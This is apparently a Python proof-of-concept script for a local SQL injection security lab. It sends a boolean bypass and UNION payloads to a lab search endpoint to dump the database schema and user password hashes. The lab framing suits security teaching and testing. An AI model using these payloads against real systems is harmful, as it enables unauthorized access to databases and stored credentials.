
"""
Proof of concept: SQL injection against the local lab search endpoint.

Run the lab first:
    python vulnerable_app.py

Then run:
    python sqli_poc.py

Only connects to the local lab server (127.0.0.1:8200).
"""

import http.client
import json
import urllib.parse

HOST = "127.0.0.1"
PORT = 8200
BASE_PATH = "/search?q="


def get(payload: str):
    """Send a request to the local SQL injection lab."""

    conn = None

    try:
        encoded_payload = urllib.parse.quote(payload, safe="")
        path = BASE_PATH + encoded_payload

        conn = http.client.HTTPConnection(
            HOST,
            PORT,
            timeout=5
        )

        conn.request(
            "GET",
            path,
            headers={"Accept": "application/json"}
        )

        resp = conn.getresponse()
        data = resp.read(1024 * 1024)

        try:
            body = json.loads(data.decode("utf-8"))
        except (json.JSONDecodeError, UnicodeDecodeError):
            body = {"error": "Invalid JSON response"}

        return resp.status, body

    except (OSError, http.client.HTTPException) as exc:
        return None, {"error": str(exc)}

    finally:
        if conn is not None:
            conn.close()


def show(title: str, payload: str, note: str) -> None:
    """Display the response from the lab."""

    status, body = get(payload)

    print(f"\n--- {title} ---")
    print(f"payload sent : {payload!r}")
    print(f"note         : {note}")
    print(f"HTTP status  : {status}")

    if "rows" in body:
        print(f"query        : {body.get('query')}")

        for row in body["rows"]:
            
            print(f"row          : {row}")

    else:
        print(f"error        : {body.get('error', 'Unknown error')}")


def main() -> None:
    print("=" * 55)
    print("       LOCAL SQL INJECTION SECURITY LAB")
    print("=" * 55)

    show(
        "1. Normal search (baseline)",
        "Bank",
        "Searches for the Bank entry."
    )

    show(
        "2. Single quote test",
        "'",
        "Tests how the application handles special SQL characters."
    )

    show(
        "3. Boolean injection test",
        "x' OR 1=1 --",
        "Tests whether user input can alter SQL query logic."
    )

    show(
        "4. UNION injection test",
        "zzz' UNION SELECT 1, name, sql FROM sqlite_master --",
        "Tests whether database metadata can be accessed."
    )

    show(
        "5. Password hash exposure test",
        "zzz' UNION SELECT id, username, password_hash FROM users --",
        "Tests whether unauthorized user-table data can be accessed."
    )

    print("\n" + "=" * 55)
    print("SQL injection lab tests completed.")
    print("=" * 55)


if __name__ == "__main__":
    main()
